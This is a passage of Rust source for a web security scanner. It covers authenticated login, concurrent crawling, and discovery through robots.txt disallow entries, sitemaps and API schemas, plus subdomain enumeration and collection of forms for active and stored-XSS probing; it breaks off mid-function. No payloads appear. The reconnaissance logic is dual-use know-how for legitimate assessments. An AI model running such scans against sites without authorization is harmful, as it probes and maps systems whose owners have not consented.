use std::{
    collections::{HashMap, HashSet, VecDeque},
    future::Future,
    net::IpAddr,
    time::Duration,
};

use anyhow::{bail, Context, Result};
use chrono::Utc;
use futures::stream::{self, StreamExt};
use reqwest::{
    header::{HeaderMap, HeaderName, HeaderValue, SET_COOKIE},
    redirect::Policy,
    Client, Method,
};
use scraper::{Html, Selector};
use serde::{Deserialize, Serialize};
use tokio::time::{sleep, timeout};
use url::Url;

use crate::{
    config::AppConfig,
    rules::{Rule, RuleMode, RuleSet},
};

#[derive(Clone, Debug, Deserialize, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ScanOptions {
    pub max_pages: usize,
    pub active_checks: bool,
    #[serde(default = "default_engine")]
    pub engine: String,
    // Never serialized in API responses to avoid leaking auth tokens.
    #[serde(default, skip_serializing)]
    pub custom_headers: HashMap<String, String>,
    #[serde(default, skip_serializing)]
    pub login: Option<LoginConfig>,
}

#[derive(Clone, Debug, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ScanRequest {
    pub target: String,
    pub profile: Option<String>,
    pub max_pages: Option<usize>,
    pub active_checks: Option<bool>,
    pub engine: Option<String>,
    pub authorized: Option<bool>,
    pub engagement_id: Option<String>,
    pub customer_name: Option<String>,
    pub engagement_name: Option<String>,
    pub authorized_by: Option<String>,
    #[serde(default)]
    pub scope_hosts: Vec<String>,
    pub scope_notes: Option<String>,
    #[serde(default)]
    pub custom_headers: HashMap<String, String>,
    #[serde(default)]
    pub login: Option<LoginConfig>,
}

#[derive(Clone, Debug, Deserialize, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct LoginConfig {
    pub login_url: String,
    #[serde(default = "default_login_method")]
    pub method: String,
    #[serde(default = "default_username_field")]
    pub username_field: String,
    #[serde(default = "default_password_field")]
    pub password_field: String,
    pub username: String,
    pub password: String,
    #[serde(default)]
    pub extra_fields: HashMap<String, String>,
    #[serde(default)]
    pub success_url: Option<String>,
    #[serde(default)]
    pub success_text: Option<String>,
    #[serde(default)]
    pub failure_text: Option<String>,
}

#[derive(Clone, Debug, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ScanProgressEvent {
    pub phase: String,
    pub percent: i32,
    pub pages_seen: usize,
    pub pages_total: usize,
    pub message: String,
}

type QueryPairs = Vec<(String, String)>;
type ProbeCase = (Url, QueryPairs, String);

#[derive(Clone, Debug, Deserialize, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ScanReport {
    #[serde(skip_serializing_if = "Option::is_none")]
    pub scan_id: Option<String>,
    pub target: String,
    pub started_at: String,
    pub finished_at: String,
    pub options: ScanOptions,
    pub pages: Vec<ScannedPage>,
    pub findings: Vec<ScanFinding>,
}

#[derive(Clone, Debug, Deserialize, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ScannedPage {
    pub url: String,
    pub status: u16,
    pub title: String,
    pub links: usize,
    pub forms: usize,
}

#[derive(Clone, Debug, Deserialize, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ScanFinding {
    pub id: String,
    pub title: String,
    pub severity: String,
    pub confidence: String,
    pub url: String,
    pub parameter: Option<String>,
    pub location: String,
    pub evidence: String,
    pub remediation: String,
    pub references: Vec<String>,
    /// Raw probe request (method, URL, redacted headers, truncated body), when captured.
    #[serde(default)]
    pub evidence_request: Option<String>,
    /// Raw probe response (status, key headers, truncated body), when captured.
    #[serde(default)]
    pub evidence_response: Option<String>,
}

#[derive(Clone, Debug)]
struct PageSnapshot {
    url: Url,
    status: u16,
    headers: HeaderMap,
    body: String,
    title: String,
    links: usize,
    forms: Vec<FormSummary>,
    assets: Vec<String>,
}

#[derive(Clone, Debug)]
struct FormSummary {
    method: String,
    action: String,
    input_names: Vec<String>,
    has_password: bool,
    has_csrf_token: bool,
}

#[derive(Clone, Debug)]
struct FormProbe {
    method: String,
    action_url: Url,
    input_names: Vec<String>,
}

pub async fn scan_target(
    target: &str,
    options: ScanOptions,
    rules: &RuleSet,
    config: &AppConfig,
) -> Result<ScanReport> {
    scan_target_with_progress(target, options, rules, config, |_| async {}).await
}

pub async fn scan_target_with_progress<F, Fut>(
    target: &str,
    options: ScanOptions,
    rules: &RuleSet,
    config: &AppConfig,
    mut on_progress: F,
) -> Result<ScanReport>
where
    F: FnMut(ScanProgressEvent) -> Fut,
    Fut: Future<Output = ()>,
{
    let start = Utc::now();
    let base_url = parse_target(target)?;
    validate_target_safety(&base_url, config).await?;

    let allow_private_targets = config.allow_private_targets;
    let client = Client::builder()
        .timeout(Duration::from_secs(config.timeout_secs))
        .redirect(Policy::custom(move |attempt| {
            if (!allow_private_targets && is_blocked_target_url(attempt.url()))
                || attempt.previous().len() >= 5
            {
                attempt.stop()
            } else {
                attempt.follow()
            }
        }))
        .user_agent("RuleScan/0.1 authorized-security-assessment")
        .default_headers(build_default_headers(&options.custom_headers))
        .cookie_store(true)
        .build()
        .context("failed to build HTTP client")?;

    if let Some(login) = options.login.as_ref() {
        on_progress(ScanProgressEvent {
            phase: "authenticating".to_string(),
            percent: 1,
            pages_seen: 0,
            pages_total: options.max_pages,
            message: format!("Signing in as {}", safe_username(&login.username)),
        })
        .await;

        authenticate_client(&client, &base_url, login, config.max_body_bytes).await?;

        on_progress(ScanProgressEvent {
            phase: "authenticated".to_string(),
            percent: 2,
            pages_seen: 0,
            pages_total: options.max_pages,
            message: "Authenticated session established".to_string(),
        })
        .await;
    }

    let mut queue = VecDeque::from([base_url.clone()]);
    for seed in discover_seed_urls(
        &client,
        &base_url,
        options.active_checks,
        config.max_body_bytes,
    )
    .await
    {
        queue.push_back(seed);
    }
    let mut visited = HashSet::new();
    let mut seen_assets = HashSet::new();
    let mut pages = Vec::new();
    let mut findings = Vec::new();
    let mut detected_tech: std::collections::BTreeMap<String, String> =
        std::collections::BTreeMap::new();
    let mut crawled_urls: Vec<Url> = Vec::new();
    let mut form_actions: Vec<Url> = Vec::new();
    let mut form_probes: Vec<FormProbe> = Vec::new();
    let mut form_actions_seen: HashSet<String> = HashSet::new();
    on_progress(ScanProgressEvent {
        phase: "crawling".to_string(),
        percent: 1,
        pages_seen: 0,
        pages_total: options.max_pages,
        message: format!("Starting crawl for {base_url}"),
    })
    .await;

    const CRAWL_CONCURRENCY: usize = 8;
    let mut in_flight: tokio::task::JoinSet<anyhow::Result<PageSnapshot>> =
        tokio::task::JoinSet::new();

    // Seed initial concurrent slots
    while in_flight.len() < CRAWL_CONCURRENCY && pages.len() + in_flight.len() < options.max_pages {
        match queue.pop_front() {
            None => break,
            Some(url) => {
                let normalized = normalize_url(url);
                if visited.insert(normalized.clone()) {
                    let c = client.clone();
                    let mb = config.max_body_bytes;
                    in_flight.spawn(async move { fetch_page(&c, normalized, mb).await });
                }
            }
        }
    }

    while let Some(join_result) = in_flight.join_next().await {
        let result = match join_result {
            Ok(r) => r,
            Err(e) => {
                tracing::warn!(error = %e, "crawl task panicked");
                continue;
            }
        };

        let snapshot = match result {
            Err(error) if pages.is_empty() && in_flight.is_empty() => return Err(error),
            Err(error) => {
                tracing::warn!(error = %error, "skipping page");
                while in_flight.len() < CRAWL_CONCURRENCY
                    && pages.len() + in_flight.len() < options.max_pages
                {
                    match queue.pop_front() {
                        None => break,
                        Some(url) => {
                            let normalized = normalize_url(url);
                            if visited.insert(normalized.clone()) {
                                let c = client.clone();
                                let mb = config.max_body_bytes;
                                in_flight
                                    .spawn(async move { fetch_page(&c, normalized, mb).await });
                            }
                        }
                    }
                }
                continue;
            }
            Ok(snapshot) => snapshot,
        };

        findings.extend(evaluate_passive_rules(&snapshot, rules));
        detect_tech_signals(&snapshot, &mut detected_tech);

        // Collect POST form action URLs for stored-XSS / active form probing
        for form in &snapshot.forms {
            if !form.action.is_empty() {
                if let Ok(action_url) = snapshot.url.join(&form.action) {
                    if same_origin(&action_url, &base_url) {
                        form_probes.push(FormProbe {
                            method: form.method.clone(),
                            action_url: action_url.clone(),
                            input_names: form.input_names.clone(),
                        });
                    }
                    if !form.method.eq_ignore_ascii_case("post") {
                        continue;
                    }
                    if form_actions_seen.insert(action_url.to_string()) {
                        form_actions.push(action_url);
                    }
                }
            }
        }

        let mut discovered_links =
            discover_same_origin_links(&snapshot.body, &snapshot.url, &base_url);
        discovered_links.extend(discover_embedded_routes(
            &snapshot.body,
            &snapshot.url,
            &base_url,
        ));
        discovered_links.extend(
            discover_asset_routes(
                &client,
                &snapshot,
                &base_url,
                &mut seen_assets,
                config.max_body_bytes,
            )
            .await,
        );

        for link in discovered_links {
            if pages.len() + queue.len() + in_flight.len() >= options.max_pages {
                break;
            }
            if should_crawl_url(&link) && !visited.contains(&link) {
                queue.push_back(link);
            }
        }

        crawled_urls.push(snapshot.url.clone());
        pages.push(ScannedPage {
            url: snapshot.url.to_string(),
            status: snapshot.status,
            title: snapshot.title,
            links: snapshot.links,
            forms: snapshot.forms.len(),
        });

        let crawl_weight = if options.active_checks { 70 } else { 95 };
        let percent = (((pages.len() as f32 / options.max_pages.max(1) as f32)
            * crawl_weight as f32)
            .round() as i32)
            .clamp(1, crawl_weight);
        on_progress(ScanProgressEvent {
            phase: "crawling".to_string(),
            percent,
            pages_seen: pages.len(),
            pages_total: options.max_pages,
            message: format!(
                "Crawled {} of up to {} URLs",
                pages.len(),
                options.max_pages
            ),
        })
        .await;

        // Fill more concurrent slots from queue
        while in_flight.len() < CRAWL_CONCURRENCY
            && pages.len() + in_flight.len() < options.max_pages
        {
            match queue.pop_front() {
                None => break,
                Some(url) => {
                    let normalized = normalize_url(url);
                    if visited.insert(normalized.clone()) {
                        let c = client.clone();
                        let mb = config.max_body_bytes;
                        in_flight.spawn(async move { fetch_page(&c, normalized, mb).await });
                    }
                }
            }
        }
    }

    if let Some(subdomain_rule) = rules
        .rules
        .iter()
        .find(|rule| rule.enabled && rule.check == "subdomain_enum_passive")
    {
        if let Some(host) = base_url.host_str() {
            let subdomains = discover_subdomains_via_crt(host).await;
            if !subdomains.is_empty() {
                findings.push(finding(
                    subdomain_rule,
                    &base_url,
                    None,
                    "certificate transparency",
                    format!(
                        "{} related subdomain(s) found via certificate transparency logs (crt.sh), not otherwise crawled: {}",
                        subdomains.len(),
                        subdomains.join(", ")
                    ),
                ));
            }
        }
    }

    if !detected_tech.is_empty() {
        if let Some(tech_rule) = rules
            .rules
            .iter()
            .find(|rule| rule.enabled && rule.check == "tech_fingerprint")
        {
            let summary = detected_tech
                .iter()
                .map(|(name, url)| format!("{name} (seen at {url})"))
                .collect::<Vec<_>>()
                .join("; ");
            findings.push(finding(
                tech_rule,
                &base_url,
                None,
                "attack surface",
                format!("Detected technology stack: {summary}"),
            ));
        }
    }

    if options.active_checks {
        on_progress(ScanProgressEvent {
            phase: "active_checks".to_string(),
            percent: 75,
            pages_seen: pages.len(),
            pages_total: options.max_pages,
            message: "Running active checks against crawled surface".to_string(),
        })
        .await;
        let active_context = ActiveCheckContext {
            client: &client,
            base_url: &base_url,
            crawled_urls: &crawled_urls,
            form_actions: &form_actions,
            form_probes: &form_probes,
            rules,
            max_body_bytes: config.max_body_bytes,
            active_rule_timeout_secs: config.active_rule_timeout_secs,
            pages_total: options.max_pages,
            has_auth_context: !options.custom_headers.is_empty() || options.login.is_some(),
        };
        findings.extend(run_active_checks(active_context, &mut on_progress).await);
        on_progress(ScanProgressEvent {
            phase: "finalizing".to_string(),
            percent: 95,
            pages_seen: pages.len(),
            pages_total: options.max_pages,
            message: "Finalizing findings".to_string(),
        })
        .await;
    }

    finalize_findings(&mut findings);

    let finished = Utc::now();
    Ok(ScanReport {
        scan_id: None,
        target: base_url.to_string(),
        started_at: start.to_rfc3339(),
        finished_at: finished.to_rfc3339(),
        options,
        pages,
        findings,
    })
}

pub fn normalize_target(target: &str) -> Result<String> {
    Ok(parse_target(target)?.to_string())
}

pub async fn normalize_allowed_target(target: &str, config: &AppConfig) -> Result<String> {
    let url = parse_target(target)?;
    validate_target_safety(&url, config).await?;
    Ok(url.to_string())
}

fn default_engine() -> String {
    "rulescan".to_string()
}

fn default_login_method() -> String {
    "POST".to_string()
}

fn default_username_field() -> String {
    "username".to_string()
}

fn default_password_field() -> String {
    "password".to_string()
}

fn build_default_headers(custom_headers: &HashMap<String, String>) -> HeaderMap {
    let mut default_headers = HeaderMap::new();
    for (name, value) in custom_headers {
        if let (Ok(header_name), Ok(header_value)) = (
            HeaderName::from_bytes(name.trim().as_bytes()),
            HeaderValue::from_str(value.trim()),
        ) {
            default_headers.insert(header_name, header_value);
        }
    }
    default_headers
}

async fn authenticate_client(
    client: &Client,
    base_url: &Url,
    login: &LoginConfig,
    max_body_bytes: usize,
) -> Result<()> {
    let login_url = resolve_same_origin_config_url(base_url, &login.login_url, "loginUrl")?;
    let username_field = login.username_field.trim();
    let password_field = login.password_field.trim();
    let username = login.username.trim();

    if username_field.is_empty() || password_field.is_empty() {
        bail!("login usernameField/passwordField cannot be empty");
    }
    if username.is_empty() || login.password.is_empty() {
        bail!("login username/password cannot be empty");
    }

    let mut form_fields = fetch_login_form_fields(client, &login_url, max_body_bytes)
        .await
        .unwrap_or_default();
    form_fields.extend(login.extra_fields.clone());
    form_fields.insert(username_field.to_string(), username.to_string());
    form_fields.insert(password_field.to_string(), login.password.clone());

    let method = login.method.trim().to_uppercase();
    let response = match method.as_str() {
        "GET" => {
            let mut url = login_url.clone();
            {
                let mut pairs = url.query_pairs_mut();
                for (name, value) in &form_fields {
                    pairs.append_pair(name, value);
                }
            }
            client
                .get(url)
                .send()
                .await
                .with_context(|| format!("failed to submit login request to {login_url}"))?
        }
        "POST" | "" => client
            .post(login_url.clone())
            .form(&form_fields)
            .send()
            .await
            .with_context(|| format!("failed to submit login request to {login_url}"))?,
        _ => bail!("login method must be GET or POST"),
    };

    let status = response.status().as_u16();
    let final_url = response.url().clone();
    let headers = response.headers().clone();
    let body = response_text(response, max_body_bytes).await;

    if status >= 400 {
        bail!(
            "login failed for {}: HTTP {status}",
            safe_username(username)
        );
    }

    if login_response_has_failure(login, &body) {
        bail!(
            "login failed for {}: failure marker was present in the response",
            safe_username(username)
        );
    }

    if let Some(success_url) = login
        .success_url
        .as_deref()
        .map(str::trim)
        .filter(|value| !value.is_empty())
    {
        verify_authenticated_url(client, base_url, success_url, login, max_body_bytes).await?;
        return Ok(());
    }

    if login_response_is_success(login, &login_url, &final_url, &headers, &body) {
        Ok(())
    } else {
        bail!(
            "login did not establish a clear authenticated session for {}",
            safe_username(username)
        )
    }
}

async fn fetch_login_form_fields(
    client: &Client,
    login_url: &Url,
    max_body_bytes: usize,
) -> Result<HashMap<String, String>> {
    let response = client
        .get(login_url.clone())
        .send()
        .await
        .with_context(|| format!("failed to load login page {login_url}"))?;
    if !response.status().is_success() {
        return Ok(HashMap::new());
    }
    let body = response_text(response, max_body_bytes).await;
    Ok(extract_login_hidden_fields(&body))
}

async fn verify_authenticated_url(
    client: &Client,
    base_url: &Url,
    success_url: &str,
    login: &LoginConfig,
    max_body_bytes: usize,
) -> Result<()> {
    let url = resolve_same_origin_config_url(base_url, success_url, "successUrl")?;
    let response = client
        .get(url.clone())
        .send()
        .await
        .with_context(|| format!("failed to verify authenticated URL {url}"))?;
    let status = response.status().as_u16();
    let final_url = response.url().clone();
    let body = response_text(response, max_body_bytes).await;

    if status >= 400
        || login_response_has_failure(login, &body)
        || looks_like_login_page(&final_url, &body)
    {
        bail!("authenticated verification failed at {url}: HTTP {status}");
    }

    if let Some(success_text) = login
        .success_text
        .as_deref()
        .map(str::trim)
        .filter(|value| !value.is_empty())
    {
        let body_lower = body.to_lowercase();
        if !body_lower.contains(&success_text.to_lowercase()) {
            bail!("authenticated verification did not contain the configured successText");
        }
    }

    Ok(())
}

fn resolve_same_origin_config_url(base_url: &Url, value: &str, field_name: &str) -> Result<Url> {
    let value = value.trim();
    if value.is_empty() {
        bail!("{field_name} cannot be empty");
    }
    let url = match Url::parse(value) {
        Ok(url) => url,
        Err(_) => base_url
            .join(value)
            .with_context(|| format!("invalid {field_name}: {value}"))?,
    };
    if !same_origin(&url, base_url) {
        bail!("{field_name} must stay on the target origin");
    }
    Ok(url)
}

fn extract_login_hidden_fields(body: &str) -> HashMap<String, String> {
    let mut fields = HashMap::new();
    let document = Html::parse_document(body);
    let Ok(selector) = Selector::parse("input[name]") else {
        return fields;
    };

    for input in document.select(&selector) {
        let value = input.value();
        let Some(name) = value.attr("name").map(str::trim).filter(|v| !v.is_empty()) else {
            continue;
        };
        let input_type = value.attr("type").unwrap_or("").to_lowercase();
        let name_lower = name.to_lowercase();
        let likely_token = name_lower.contains("csrf")
            || name_lower.contains("token")
            || name_lower.contains("nonce")
            || name_lower.contains("authenticity");
        if input_type == "hidden" || likely_token {
            fields.insert(
                name.to_string(),
                value.attr("value").unwrap_or("").to_string(),
            );
        }
    }

    fields
}

async fn response_text(response: reqwest::Response, max_body_bytes: usize) -> String {
    match response.bytes().await {
        Ok(bytes) => {
            let cap = bytes.len().min(max_body_bytes);
            String::from_utf8_lossy(&bytes[..cap]).to_string()
        }
        Err(_) => String::new(),
    }
}

fn login_response_has_failure(login: &LoginConfig, body: &str) -> bool {
    if let Some(marker) = login
        .failure_text
        .as_deref()
        .map(str::trim)
        .filter(|value| !value.is_empty())
    {
        return body.to_lowercase().contains(&marker.to_lowercase());
    }

    let lower = body.to_lowercase();
    lower.contains("invalid password")
        || lower.contains("invalid username")
        || lower.contains("incorrect password")
        || lower.contains("login failed")
        || lower.contains("authentication failed")
}

fn login_response_is_success(
    login: &LoginConfig,
    login_url: &Url,
    final_url: &Url,
    headers: &HeaderMap,
    body: &str,
) -> bool {
    if let Some(marker) = login
        .success_text
        .as_deref()
        .map(str::trim)
        .filter(|value| !value.is_empty())
    {
        return body.to_lowercase().contains(&marker.to_lowercase());
    }

    let set_cookie = headers.get_all(SET_COOKIE).iter().next().is_some();
    set_cookie || !same_login_route(login_url, final_url) || !looks_like_login_page(final_url, body)
}

fn same_login_route(login_url: &Url, final_url: &Url) -> bool {
    same_origin(login_url, final_url)
        && login_url.path().trim_end_matches('/') == final_url.path().trim_end_matches('/')
}

fn looks_like_login_page(url: &Url, body: &str) -> bool {
    let path = url.path().to_lowercase();
    let body = body.to_lowercase();
    let login_path = path.contains("login")
        || path.contains("signin")
        || path.contains("sign-in")
        || path.contains("auth");
    login_path && body.contains("password") && body.contains("<form")
}

fn safe_username(username: &str) -> String {
    let trimmed = username.trim();
    if trimmed.len() <= 64 {
        return trimmed.to_string();
    }
    format!("{}...", trimmed.chars().take(64).collect::<String>())
}

fn parse_target(target: &str) -> Result<Url> {
    let url = Url::parse(target).with_context(|| format!("invalid target URL: {target}"))?;
    match url.scheme() {
        "http" | "https" => Ok(url),
        scheme => bail!("unsupported URL scheme: {scheme}. Use http or https"),
    }
}

async fn validate_target_safety(url: &Url, config: &AppConfig) -> Result<()> {
    if config.allow_private_targets {
        return Ok(());
    }

    if is_blocked_target_url(url) {
        bail!("target resolves to a private, loopback, link-local, multicast, or otherwise unsafe address; set RULESCAN_ALLOW_PRIVATE_TARGETS=true only for isolated internal labs");
    }

    let host = url.host_str().context("target URL must include a host")?;
    let port = url
        .port_or_known_default()
        .context("target URL must include a resolvable port")?;
    let addrs = tokio::net::lookup_host((host, port))
        .await
        .with_context(|| format!("failed to resolve target host: {host}"))?;

    for addr in addrs {
        if is_blocked_ip(addr.ip()) {
            bail!("target host resolves to blocked address {}", addr.ip());
        }
    }

    Ok(())
}

fn is_blocked_target_url(url: &Url) -> bool {
    let Some(host) = url.host_str() else {
        return true;
    };

    let lower = host.trim_end_matches('.').to_lowercase();
    if lower == "localhost"
        || lower.ends_with(".localhost")
        || lower == "local"
        || lower.ends_with(".local")
    {
        return true;
    }

    host.parse::<IpAddr>().is_ok_and(is_blocked_ip)
}

fn is_blocked_ip(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(ip) => {
            ip.is_private()
                || ip.is_loopback()
                || ip.is_link_local()
                || ip.is_unspecified()
                || ip.is_broadcast()
                || ip.is_multicast()
        }
        IpAddr::V6(ip) => {
            ip.is_loopback()
                || ip.is_unspecified()
                || ip.is_multicast()
                || is_unique_local_v6(ip)
                || is_unicast_link_local_v6(ip)
        }
    }
}

fn is_unique_local_v6(ip: std::net::Ipv6Addr) -> bool {
    (ip.segments()[0] & 0xfe00) == 0xfc00
}

fn is_unicast_link_local_v6(ip: std::net::Ipv6Addr) -> bool {
    (ip.segments()[0] & 0xffc0) == 0xfe80
}

async fn fetch_page(client: &Client, url: Url, max_body_bytes: usize) -> Result<PageSnapshot> {
    let mut last_error: Option<anyhow::Error> = None;
    let response = {
        let mut selected = None;
        for attempt in 0..2 {
            match client.get(url.clone()).send().await {
                Ok(response) => {
                    let status = response.status();
                    if attempt == 0 && matches!(status.as_u16(), 429 | 500 | 502 | 503 | 504) {
                        sleep(Duration::from_millis(350)).await;
                        continue;
                    }
                    selected = Some(response);
                    break;
                }
                Err(error) => {
                    last_error = Some(error.into());
                    if attempt == 0 {
                        sleep(Duration::from_millis(250)).await;
                    }
                }
            }
        }
        selected
    }
    .ok_or_else(|| last_error.unwrap_or_else(|| anyhow::anyhow!("request failed for {url}")))?;
    let status = response.status().as_u16();
    let headers = response.headers().clone();
    let bytes = response
        .bytes()
        .await
        .with_context(|| format!("failed to read response body for {url}"))?;
    let cap = bytes.len().min(max_body_bytes);
    let body = String::from_utf8_lossy(&bytes[..cap]).to_string();
    let (title, links, forms, assets) = inspect_html(&body, &url);

    Ok(PageSnapshot {
        url,
        status,
        headers,
        body,
        title,
        links,
        forms,
        assets,
    })
}

fn inspect_html(body: &str, base_url: &Url) -> (String, usize, Vec<FormSummary>, Vec<String>) {
    let document = Html::parse_document(body);
    let title_selector = Selector::parse("title").expect("valid selector");
    let link_selector = Selector::parse("a[href]").expect("valid selector");
    let form_selector = Selector::parse("form").expect("valid selector");
    let input_selector = Selector::parse("input").expect("valid selector");
    let script_selector = Selector::parse("script[src]").expect("valid selector");
    let stylesheet_selector = Selector::parse("link[href]").expect("valid selector");
    let image_selector = Selector::parse("img[src]").expect("valid selector");

    let title = document
        .select(&title_selector)
        .next()
        .map(|node| node.text().collect::<Vec<_>>().join(" ").trim().to_string())
        .filter(|value| !value.is_empty())
        .unwrap_or_else(|| "(untitled)".to_string());

    let links = document.select(&link_selector).count();

    let mut forms = Vec::new();
    for form in document.select(&form_selector) {
        let method = form.value().attr("method").unwrap_or("get").to_lowercase();
        let action = form.value().attr("action").unwrap_or("").to_string();
        let mut input_names = Vec::new();
        let mut has_password = false;
        let mut has_csrf_token = false;

        for input in form.select(&input_selector) {
            let input_type = input.value().attr("type").unwrap_or("text").to_lowercase();
            let name = input.value().attr("name").unwrap_or("").to_lowercase();
            let id = input.value().attr("id").unwrap_or("").to_lowercase();
            has_password |= input_type == "password";
            has_csrf_token |= is_csrf_token_name(&name) || is_csrf_token_name(&id);
            if !name.is_empty()
                && !matches!(
                    input_type.as_str(),
                    "submit" | "button" | "reset" | "file" | "image"
                )
            {
                input_names.push(name);
            }
        }
        input_names.sort();
        input_names.dedup();

        forms.push(FormSummary {
            method,
            action,
            input_names,
            has_password,
            has_csrf_token,
        });
    }

    let mut assets = Vec::new();
    for selector in [&script_selector, &stylesheet_selector, &image_selector] {
        for node in document.select(selector) {
            let attr = node
                .value()
                .attr("src")
                .or_else(|| node.value().attr("href"));
            if let Some(raw) = attr {
                if let Ok(resolved) = base_url.join(raw) {
                    assets.push(resolved.to_string());
                }
            }
        }
    }

    (title, links, forms, assets)
}

fn is_csrf_token_name(value: &str) -> bool {
    value.contains("csrf")
        || value.contains("_token")
        || value.contains("authenticity")
        || value.contains("requestverificationtoken")
}

async fn discover_seed_urls(
    client: &Client,
    base_url: &Url,
    include_sensitive_robot_paths: bool,
    max_body_bytes: usize,
) -> Vec<Url> {
    let mut discovered = Vec::new();
    let mut sitemap_urls = Vec::new();

    let mut robots_url = base_url.clone();
    robots_url.set_path("/robots.txt");
    robots_url.set_query(None);
    if let Ok(resp) = client.get(robots_url).send().await {
        if resp.status().is_success() {
            if let Ok(bytes) = resp.bytes().await {
                let cap = bytes.len().min(max_body_bytes.min(256_000));
                let body = String::from_utf8_lossy(&bytes[..cap]);
                for line in body.lines() {
                    let trimmed = line.trim();
                    let lower = trimmed.to_lowercase();
                    if lower.starts_with("sitemap:") {
                        let raw = trimmed.split_once(':').map(|(_, v)| v.trim()).unwrap_or("");
                        if let Ok(url) = Url::parse(raw) {
                            if same_origin(&url, base_url) {
                                sitemap_urls.push(url);
                            }
                        }
                    } else if include_sensitive_robot_paths
                        && (lower.starts_with("allow:") || lower.starts_with("disallow:"))
                    {
                        let raw = trimmed.split_once(':').map(|(_, v)| v.trim()).unwrap_or("");
                        if is_robot_path_candidate(raw) {
                            if let Ok(url) = base_url.join(raw) {
                                if same_origin(&url, base_url) && should_crawl_url(&url) {
                                    discovered.push(normalize_url(url));
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    let mut default_sitemap = base_url.clone();
    default_sitemap.set_path("/sitemap.xml");
    default_sitemap.set_query(None);
    sitemap_urls.push(default_sitemap);
    sitemap_urls.truncate(8);

    for sitemap_url in sitemap_urls {
        if let Ok(resp) = client.get(sitemap_url).send().await {
            if !resp.status().is_success() {
                continue;
            }
            let Ok(bytes) = resp.bytes().await else {
                continue;
            };
            let cap = bytes.len().min(max_body_bytes.min(1_000_000));
            let body = String::from_utf8_lossy(&bytes[..cap]);
            for url in discover_sitemap_locations(&body, base_url) {
                discovered.push(url);
                if discovered.len() >= 100 {
                    return dedupe_urls(discovered);
                }
            }
        }
    }

    discovered.extend(discover_api_schema_urls(client, base_url, max_body_bytes).await);

    dedupe_urls(discovered)
}

fn is_robot_path_candidate(value: &str) -> bool {
    let value = value.trim();
    value.starts_with('/')
        && !value.contains('*')
        && !value.contains('$')
        && value.len() > 1
        && value.len() < 256
}

fn discover_sitemap_locations(body: &str, base_url: &Url) -> Vec<Url> {
    let mut urls = Vec::new();
    let loc_regex = regex::Regex::new(r"(?is)<loc>\s*([^<\s]+)\s*</loc>").expect("valid regex");
    for captures in loc_regex.captures_iter(body) {
        let Some(raw) = captures.get(1).map(|m| html_unescape(m.as_str())) else {
            continue;
        };
        if let Ok(mut url) = Url::parse(&raw) {
            url.set_fragment(None);
            if same_origin(&url, base_url) && should_crawl_url(&url) {
                urls.push(url);
            }
        }
    }
    urls
}

async fn discover_api_schema_urls(
    client: &Client,
    base_url: &Url,
    max_body_bytes: usize,
) -> Vec<Url> {
    let schema_paths = [
        "/openapi.json",
        "/swagger.json",
        "/api-docs",
        "/api/docs",
        "/v3/api-docs",
        "/swagger/v1/swagger.json",
    ];
    let mut urls = Vec::new();

    for path in schema_paths {
        let Ok(schema_url) = base_url.join(path) else {
            continue;
        };
        let Ok(resp) = client.get(schema_url).send().await else {
            continue;
        };
        if !resp.status().is_success() {
            continue;
        }
        let Ok(bytes) = resp.bytes().await else {
            continue;
        };
        let cap = bytes.len().min(max_body_bytes.min(1_500_000));
        let Ok(value) = serde_json::from_slice::<serde_json::Value>(&bytes[..cap]) else {
            continue;
        };
        let Some(paths) = value.get("paths").and_then(|v| v.as_object()) else {
            continue;
        };

        for raw_path in paths.keys().take(250) {
            let candidate_path = materialize_api_path_template(raw_path);
            if let Ok(mut url) = base_url.join(&candidate_path) {
                url.set_fragment(None);
                if same_origin(&url, base_url) && should_crawl_url(&url) {
                    urls.push(url);
                }
            }
        }
    }

    dedupe_urls(urls)
}

fn materialize_api_path_template(path: &str) -> String {
    let mut output = path.trim().to_string();
    let braced = regex::Regex::new(r"\{[^}/]+\}").expect("valid regex");
    output = braced.replace_all(&output, "1").to_string();
    let colon = regex::Regex::new(r":([A-Za-z_][A-Za-z0-9_]*)").expect("valid regex");
    output = colon.replace_all(&output, "1").to_string();
    if output.starts_with('/') {
        output
    } else {
        format!("/{output}")
    }
}

fn discover_same_origin_links(body: &str, page_url: &Url, base_url: &Url) -> Vec<Url> {
    let document = Html::parse_document(body);
    let selector = Selector::parse("a[href]").expect("valid selector");
    let mut links = Vec::new();

    for node in document.select(&selector) {
        let Some(raw_href) = node.value().attr("href") else {
            continue;
        };
        let Ok(mut href) = page_url.join(raw_href) else {
            continue;
        };
        href.set_fragment(None);
        if same_origin(&href, base_url) && should_crawl_url(&href) {
            links.push(href);
        }
    }

    links
}

fn discover_embedded_routes(body: &str, page_url: &Url, base_url: &Url) -> Vec<Url> {
    let mut urls = Vec::new();
    let route_regex =
        regex::Regex::new(r#"[\"']((?:https?://[^\"'\s<>]+)|(?:/[A-Za-z0-9._~!$&()*+,;=:@%/-]+(?:\?[^\"'\s<>]*)?))[\"']"#)
            .expect("valid regex");

    for captures in route_regex.captures_iter(body) {
        let Some(raw) = captures.get(1).map(|m| html_unescape(m.as_str())) else {
            continue;
        };
        if let Some(url) = resolve_discovered_url(&raw, page_url, base_url) {
            urls.push(url);
            if urls.len() >= 80 {
                break;
            }
        }
    }

    dedupe_urls(urls)
}

async fn discover_asset_routes(
    client: &Client,
    page: &PageSnapshot,
    base_url: &Url,
    seen_assets: &mut HashSet<String>,
    max_body_bytes: usize,
) -> Vec<Url> {
    let mut urls = Vec::new();
    let mut fetched = 0;

    for asset in &page.assets {
        if fetched >= 4 {
            break;
        }
        let Ok(asset_url) = Url::parse(asset) else {
            continue;
        };
        if !same_origin(&asset_url, base_url) || !is_javascript_asset(&asset_url) {
            continue;
        }
        let asset_key = asset_url.to_string();
        if !seen_assets.insert(asset_key) {
            continue;
        }
        fetched += 1;

        let Ok(resp) = client.get(asset_url.clone()).send().await else {
            continue;
        };
        if !resp.status().is_success() {
            continue;
        }
        let Ok(bytes) = resp.bytes().await else {
            continue;
        };
        let cap = bytes.len().min(max_body_bytes.min(512_000));
        let body = String::from_utf8_lossy(&bytes[..cap]);
